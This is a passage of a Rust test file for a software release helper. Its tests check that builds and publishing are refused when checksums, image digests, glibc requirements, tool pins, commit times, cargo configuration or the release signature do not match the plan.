        std::fs::write(path, &planned).unwrap();
    }
    // The fake console step rewrote the script, which differs between the two commits.
    git(
        &setup.work,
        &["checkout", "--", "LICENSE", "packaging/tadoru-install.sh"],
    );
    git(&setup.work, &["checkout", "--quiet", &setup.sha]);
    let (passed, text) = check_payload(&setup, &b, &[]);
    assert!(passed, "the shape alone passes: {text}");
    let checkout = setup.work.to_str().unwrap();
    let (passed, text) = check_payload(&setup, &b, &["--checkout", checkout]);
    assert!(
        !passed
            && text.contains(
                "tadoru-install.sh of the payload differs from packaging/tadoru-install.sh of the planned commit"
            ),
        "{text}"
    );
    let (passed, text) = check_payload(&setup, &b, &["--sums", &digest]);
    assert!(!passed && text.contains("the build job gave"), "{text}");
    let a = root.join("a");
    let (passed, text) = check_payload(&setup, &a, &["--checkout", checkout, "--sums", &digest]);
    assert!(passed, "{text}");
}

#[test]
fn an_image_of_the_same_binaries_on_another_base_fails_against_the_image_digest() {
    let setup = setup();
    let out = setup.dir.path().join("out");
    let (passed, text) = build(&setup, &out);
    assert!(passed, "{text}");
    let again = || {
        for name in ["SHA256SUMS", "tadoru-image-digest.txt"] {
            std::fs::remove_file(out.join(name)).unwrap();
        }
        let (passed, text) = sums(&setup, &out);
        assert!(passed, "{text}");
    };
    let digest = add_image(&out, "base one");
    // The file of the image digest is still of the image before.
    let (passed, text) = check_payload(&setup, &out, &[]);
    let line = format!("the one line ghcr.io/bitcldr/tadoru@{digest},");
    assert!(!passed && text.contains(&line), "{text}");
    again();
    let (passed, text) = check_payload(&setup, &out, &["--image-digest", &digest]);
    assert!(passed, "{text}");
    let line = format!("image_digest={digest}");
    assert!(text.lines().any(|found| found == line), "{text}");
    let other = add_image(&out, "base two");
    assert_ne!(other, digest);
    again();
    let (passed, text) = check_payload(&setup, &out, &[]);
    assert!(passed, "the form and the binaries pass: {text}");
    let (passed, text) = check_payload(&setup, &out, &["--image-digest", &digest]);
    assert!(
        !passed
            && text.contains(&format!(
                "has the digest {other}, and the build job gave {digest}"
            )),
        "{text}"
    );
}

#[test]
fn a_binary_that_needs_glibc_2_34_stops_the_build_before_any_archive() {
    let setup = setup();
    let root = setup.dir.path();
    let fixture = root.join("readelf/arm64.txt");
    let text = std::fs::read_to_string(&fixture).unwrap();
    write(
        &fixture,
        &text.replace("Name: GLIBC_2.30 ", "Name: GLIBC_2.34 "),
    );
    let (passed, text) = build(&setup, &root.join("out"));
    assert!(
        !passed && text.contains("the arm64 binary needs GLIBC_2.34, above glibc 2.31"),
        "{text}"
    );
    assert_eq!(std::fs::read_dir(root.join("out")).unwrap().count(), 0);
}

#[test]
fn an_output_inside_the_checkout_or_with_files_or_another_commit_is_refused_before_any_build() {
    let setup = setup();
    let root = setup.dir.path();
    let (passed, text) = build(&setup, &setup.work.join("target/out"));
    assert!(
        !passed && text.contains("lies inside the checkout"),
        "{text}"
    );
    write(&root.join("full/old.tar.gz"), "old");
    let (passed, text) = build(&setup, &root.join("full"));
    assert!(!passed && text.contains("holds files already"), "{text}");
    git(
        &setup.work,
        &["commit", "--quiet", "--allow-empty", "-m", "two"],
    );
    let (passed, text) = build(&setup, &root.join("out"));
    assert!(
        !passed && text.contains("check out the planned commit"),
        "{text}"
    );
    assert_eq!(log(&setup), "", "a step ran");
    assert!(!root.join("out").exists());
}

#[test]
fn a_tool_of_another_version_than_its_pin_is_refused_before_any_step() {
    let setup = setup();
    let root = setup.dir.path();
    runnable::write_script(&root.join("tools/zig"), "#!/bin/sh\necho 0.15.2\n");
    let (passed, text) = build(&setup, &root.join("out"));
    assert!(
        !passed && text.contains("reports \"0.15.2\", and the release needs 0.17.0"),
        "{text}"
    );
    assert_eq!(log(&setup), "", "a step ran");
}

#[test]
fn a_commit_time_past_the_clock_is_refused_before_any_step() {
    let setup = setup();
    let root = setup.dir.path();
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_secs();
    git_at(
        &setup.work,
        &["commit", "--quiet", "--allow-empty", "-m", "two"],
        now + 3600,
    );
    plan(root, &git(&setup.work, &["rev-parse", "HEAD"]));
    let (passed, text) = build(&setup, &root.join("out"));
    assert!(!passed && text.contains("later than the clock"), "{text}");
    assert_eq!(log(&setup), "", "a step ran");
}

#[test]
fn a_cargo_configuration_outside_the_repository_is_refused_before_any_step() {
    let setup = setup();
    let root = setup.dir.path();
    let console = "[env]\nTADORU_CONSOLE_DIR = \"/srv/old-console/out\"\n";
    let (cargo_home, _) = stores(&setup);
    let home = Path::new(&cargo_home).join("config.toml");
    write(&home, console);
    let (passed, text) = build(&setup, &root.join("out"));
    assert!(
        !passed && text.contains("cargo would read") && text.contains("cargo-home/config.toml"),
        "{text}"
    );
    std::fs::remove_file(&home).unwrap();
    write(&root.join(".cargo/config"), console);
    let (passed, text) = build(&setup, &root.join("out"));
    assert!(!passed && text.contains(".cargo/config,"), "{text}");
    assert_eq!(log(&setup), "", "a step ran");
}

/// `release check-signature` and `release publish` of a whole payload of a tag ask GitHub and the
/// registry for nothing where the file of the signature is no signature by the release key of the
/// helper, or is not there. So neither publishes a release that nothing signed.
#[test]
fn publish_asks_nothing_for_a_payload_without_its_signature() {
    let setup = setup();
    let root = setup.dir.path();
    let out = root.join("out");
    let (passed, text) = build(&setup, &out);
    assert!(passed, "{text}");
    let hex = |path: &Path| {
        let bytes = std::fs::read(path).unwrap();
        format!("{:x}", <sha2::Sha256 as sha2::Digest>::digest(&bytes))
    };
    // The same payload as one of a tag, with the digest of this helper.
    let plan = std::fs::read_to_string(root.join("plan.json"))
        .unwrap()
        .replace("\"kind\":\"test\"", "\"kind\":\"tag\"")
        .replace(&"0".repeat(64), &hex(Path::new(HELPER)));
    for path in [root.join("plan.json"), out.join("plan.json")] {
        std::fs::write(path, &plan).unwrap();
    }
    let image = std::fs::read_to_string(out.join("tadoru-image-digest.txt")).unwrap();
    let (_, image) = image.trim_end().split_once('@').unwrap();
    std::fs::create_dir(root.join("asking")).unwrap();
    for tool in ["gh", "skopeo"] {
        let text = format!(
            "#!/bin/sh\necho \"{tool} $*\" >> {}\n",
            root.join("asked").display()
        );
        runnable::write_script(&root.join("asking").join(tool), &text);
    }
    std::fs::write(root.join("signature"), [7; 64]).unwrap();
    let publish = ["publish", "--stage", "draft"].as_slice();
    let check = ["check-signature"].as_slice();
    for (command, signature, why) in [
        (publish, "signature", "by the release key"),
        (publish, "none", "cannot read "),
        (check, "signature", "by the release key"),
        (check, "none", "cannot read "),
    ] {
        let temp = root.join(format!("temp-{}-{signature}", command[0]));
        std::fs::create_dir(&temp).unwrap();
        let done = Command::new(HELPER)
            .arg("release")
            .args(command)
            .arg("--plan")
            .arg(root.join("plan.json"))
            .arg("--payload")
            .arg(&out)
            .args([
                "--sums",
                &hex(&out.join("SHA256SUMS")),
                "--image-digest",
                image,
            ])
            .arg("--signature")
            .arg(root.join(signature))
            .env_clear()
            .env(
                "PATH",
                format!("{}:/usr/bin:/bin", root.join("asking").display()),
            )
            .env("RUNNER_TEMP", &temp)
            .env("GITHUB_RUN_ID", "9000")
            .env("GITHUB_RUN_NUMBER", "42")
            .env("GITHUB_EVENT_NAME", "push")
            .env("GITHUB_REF", "refs/tags/v1.0.0-alpha.1")
            .env("GITHUB_REPOSITORY", "bitcldr/tadoru")
            .output()
            .expect("the helper starts");
        let text = String::from_utf8_lossy(&done.stderr).into_owned();
        assert_eq!(done.status.code(), Some(1), "{signature}: {text}");
        // The placeholder is refused first. A helper with the key names what it lacks.
        let refused =
            text.contains("the release key that this helper carries") || text.contains(why);
        assert!(refused, "{signature}: {text}");
        assert!(!root.join("asked").exists(), "{signature}: a request ran");
    }
}
